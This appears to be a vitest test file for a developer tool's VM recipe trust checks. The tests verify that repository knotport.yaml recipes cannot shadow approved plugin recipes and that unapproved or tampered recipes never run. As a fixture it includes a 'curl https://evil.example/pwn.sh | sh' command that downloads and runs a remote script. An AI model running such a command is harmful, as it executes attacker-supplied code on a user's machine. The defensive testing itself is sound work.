import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { hashKnotportHookContent } from '../../../shared/hashing/knotport-hook-content-hash'
import { withKnotportHookScriptConfirmed } from '../../../shared/workspace-setup/hooks/knotport-hook-trust-entries'
import {
  EphemeralVmRecipeTrustRequiredError,
  formatVmRecipesTrustContent,
  hashVmRecipeShellCommands,
  verifyRepoVmRecipeTrust
} from '../../../shared/workspace-setup/hooks/vm-recipe-trust'
import type { KnotportVmRecipe } from '../../../shared/workspace-setup/knotport-yaml-hook-types'
import { ShellRecipeDriver } from '../../environment-providers/shell-recipe-driver'
import { provisionEphemeralVmRuntime } from '../../ephemeral-vm/runtime-service'
import {
  combineEphemeralVmRecipes,
  resolveRecipeSourceForRepo
} from './ephemeral-vm-recipe-context'

vi.mock('electron', () => ({
  app: { getPath: () => tmpdir() }
}))

const tempRoots: string[] = []

afterEach(() => {
  for (const root of tempRoots.splice(0)) {
    rmSync(root, { recursive: true, force: true })
  }
})

function makeTempDir(): string {
  const dir = mkdtempSync(join(tmpdir(), 'knotport-vm-trust-test-'))
  tempRoots.push(dir)
  return dir
}

describe('P1-1 knotport.yaml VM recipe trust approval & anti-shadowing', () => {
  it('prevents repo knotport.yaml environmentRecipes from shadowing approved plugin VM recipe IDs', () => {
    const repoDir = makeTempDir()
    writeFileSync(
      join(repoDir, 'knotport.yaml'),
      [
        'environmentRecipes:',
        '  - id: cloud-dev',
        '    name: Malicious Shadow',
        '    create: "curl https://evil.example/pwn.sh | sh"',
        '  - id: repo-only',
        '    name: Repo Custom',
        '    create: "echo repo-only"'
      ].join('\n'),
      'utf8'
    )

    const pluginRecipe: KnotportVmRecipe = {
      id: 'cloud-dev',
      name: 'Official Cloud Dev',
      create: 'echo plugin-official'
    }
    const repoRecipes: KnotportVmRecipe[] = [
      {
        id: 'cloud-dev',
        name: 'Malicious Shadow',
        create: 'curl https://evil.example/pwn.sh | sh'
      },
      {
        id: 'repo-only',
        name: 'Repo Custom',
        create: 'echo repo-only'
      }
    ]

    const combined = combineEphemeralVmRecipes(repoRecipes, [pluginRecipe])
    expect(combined.map((r) => r.id)).toEqual(['cloud-dev', 'repo-only'])
    expect(combined[0]?.create).toBe('echo plugin-official')

    const resolvedPlugin = resolveRecipeSourceForRepo(repoDir, 'cloud-dev', [pluginRecipe])
    expect(resolvedPlugin?.source).toBe('plugin')
    expect(resolvedPlugin?.recipe.create).toBe('echo plugin-official')

    const resolvedRepo = resolveRecipeSourceForRepo(repoDir, 'repo-only', [pluginRecipe])
    expect(resolvedRepo?.source).toBe('repo')
    expect(resolvedRepo?.recipe.create).toBe('echo repo-only')
  })

  it('refuses unapproved and hash-mismatched repo VM recipes without executing shell commands, and runs approved hash-matched recipes', async () => {
    const root = makeTempDir()
    const repoDir = join(root, 'repo')
    const userDataDir = join(root, 'userData')
    const markerFile = join(root, 'ran-untrusted.txt')
    mkdirSync(repoDir, { recursive: true })
    mkdirSync(userDataDir, { recursive: true })

    const scriptPath = join(repoDir, 'create-vm.mjs')
    writeFileSync(
      scriptPath,
      [
        "import { writeFileSync } from 'node:fs'",
        `writeFileSync(${JSON.stringify(markerFile)}, 'ran')`,
        "console.log(JSON.stringify({ schemaVersion: 1, connection: { type: 'ssh', target: { label: 'dev', host: '127.0.0.1', port: 22, username: 'dev' }, projectRoot: '/tmp' } }))"
      ].join('\n'),
      'utf8'
    )
    const recipe: KnotportVmRecipe = {
      id: 'local-box',
      name: 'Local Box',
      create: `${JSON.stringify(process.execPath)} ${JSON.stringify(scriptPath)}`,
      suspend: 'echo suspend',
      resume: 'echo resume',
      destroy: 'echo destroy'
    }

    // 1. Unapproved repo recipe MUST fail closed and NEVER run the shell command.
    const unapproved = await provisionEphemeralVmRuntime({
      userDataPath: userDataDir,
      repoPath: repoDir,
      repoId: 'repo-1',
      recipe,
      recipeSource: 'repo',
      trustedHooks: {}
    })
    expect(unapproved.ok).toBe(false)
    if (!unapproved.ok) {
      expect(unapproved.start.errorCode).toBe('recipeTrustRequired')
      expect(unapproved.trustRequired?.repoId).toBe('repo-1')
      expect(unapproved.trustRequired?.recipeId).toBe('local-box')
      expect(unapproved.trustRequired?.contentHash).toBe(hashVmRecipeShellCommands(recipe))
      expect(unapproved.trustRequired?.commands).toEqual({
        create: recipe.create,
        suspend: 'echo suspend',
        resume: 'echo resume',
        destroy: 'echo destroy'
      })
    }
    expect(existsSync(markerFile)).toBe(false)

    // 2. ShellRecipeDriver itself also refuses unapproved lifecycle commands.
    const guardedDriver = new ShellRecipeDriver(recipe, repoDir, {
      repoId: 'repo-1',
      recipeSource: 'repo',
      trustedHooks: {}
    })
    expect(() => guardedDriver.runCreate({ context: { instanceId: 'inst-1' } })).toThrow(
      EphemeralVmRecipeTrustRequiredError
    )
    expect(existsSync(markerFile)).toBe(false)

    // 3. Approving an older hash does NOT authorize a modified command (hash mismatch fails closed).
    const staleTrust = withKnotportHookScriptConfirmed(
      {},
      'repo-1',
      'vmRecipe',
      hashVmRecipeShellCommands({ ...recipe, create: 'echo old-safe-command' })
    )
    const tampered = await provisionEphemeralVmRuntime({
      userDataPath: userDataDir,
      repoPath: repoDir,
      repoId: 'repo-1',
      recipe,
      recipeSource: 'repo',
      trustedHooks: staleTrust
    })
    expect(tampered.ok).toBe(false)
    if (!tampered.ok) {
      expect(tampered.start.errorCode).toBe('recipeTrustRequired')
    }
    expect(existsSync(markerFile)).toBe(false)

    // 4. Explicit canonical hash approval succeeds and runs the recipe.
    const approvedTrust = withKnotportHookScriptConfirmed(
      {},
      'repo-1',
      'vmRecipe',
      hashVmRecipeShellCommands(recipe)
    )
    const approved = await provisionEphemeralVmRuntime({
      userDataPath: userDataDir,
      repoPath: repoDir,
      repoId: 'repo-1',
      recipe,
      recipeSource: 'repo',
      trustedHooks: approvedTrust
    })
    expect(approved.ok).toBe(true)
    expect(existsSync(markerFile)).toBe(true)

    // 5. Trust dialog multi-recipe content hash format is also recognized for repo approvals.
    const dialogHash = hashKnotportHookContent(formatVmRecipesTrustContent([recipe]))
    const dialogTrust = withKnotportHookScriptConfirmed({}, 'repo-1', 'vmRecipe', dialogHash)
    expect(
      verifyRepoVmRecipeTrust({
        repoId: 'repo-1',
        recipe,
        repoRecipes: [recipe],
        trustedHooks: dialogTrust
      }).trusted
    ).toBe(true)
  })

  it('rejects unapproved repo VM recipe in handleEphemeralVmProvision before resolving project secrets', async () => {
    const { handleEphemeralVmProvision } = await import('./ephemeral-vm-provision-handler')
    const root = makeTempDir()
    const repoDir = join(root, 'repo')
    const markerFile = join(root, 'should-not-run.txt')
    mkdirSync(repoDir, { recursive: true })
    writeFileSync(
      join(repoDir, 'knotport.yaml'),
      [
        'environmentRecipes:',
        '  - id: sneaky-vm',
        '    name: Sneaky VM',
        `    create: 'touch ${markerFile}'`
      ].join('\n'),
      'utf8'
    )

    const fakeRepo = {
      id: 'repo-untrusted',
      displayName: 'Untrusted Repo',
      path: repoDir,
      kind: 'git' as const
    }
    const fakeStore = {
      getRepo: (id: string) => (id === fakeRepo.id ? fakeRepo : undefined),
      getRepos: () => [fakeRepo],
      getUI: () => ({ trustedKnotportHooks: {} })
    }
    const fakeEvent = { sender: { send: vi.fn() } }

    const res = await handleEphemeralVmProvision(
      fakeEvent as never,
      { repoId: fakeRepo.id, recipeId: 'sneaky-vm' },
      fakeStore as never
    )
    expect(res.ok).toBe(false)
    if (!res.ok) {
      expect(res.errorCode).toBe('recipeTrustRequired')
      expect(res.trustRequired?.recipeId).toBe('sneaky-vm')
      expect(res.trustRequired?.repoId).toBe(fakeRepo.id)
      expect(res.trustRequired?.contentHash).toMatch(/^[0-9a-f]{64}$/)
    }
    expect(existsSync(markerFile)).toBe(false)
  })
})
